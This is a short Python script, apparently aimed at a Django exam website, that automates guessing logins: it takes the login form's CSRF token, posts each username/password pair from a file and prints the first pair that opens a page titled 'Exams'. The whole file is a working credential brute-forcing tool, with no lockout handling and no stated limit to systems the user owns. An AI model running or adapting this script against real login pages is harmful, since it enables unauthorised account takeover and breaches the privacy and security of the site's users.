import sys
import requests
import bs4 as bs
import random

def extract_token(response):
	soup = bs.BeautifulSoup(response.text, 'html.parser')
	for i in soup.find_all('input'):
		if i.get('name') == 'csrfmiddlewaretoken':
			return i.get('value')
	return None

def isloggedin(response):
	soup = bs.BeautifulSoup(response.text, 'html.parser')
	return soup.title.text.startswith('Exams')

def test_creds(address, candidates):
	login_address = address + "/login/"
	with requests.Session() as session:
		csrf_response = session.get(login_address)
		csrf_token = extract_token(csrf_response)
		for cred in candidates:
			data = {
				'username': cred[0],
				'password': cred[1],
				'csrfmiddlewaretoken': csrf_token
			}
			response = session.post(login_address, data=data)
			if isloggedin(response):
				return (cred[0], cred[1])
	return None

def main(argv):
	address = sys.argv[1]
	fname = sys.argv[2]
	candidates = [p.strip().split() for p in open(fname)]
	print(test_creds(address, candidates))

if __name__ == "__main__":
	if len(sys.argv) != 3:
		print('usage: python %s address filename' % sys.argv[0])
	else:
		main(sys.argv)
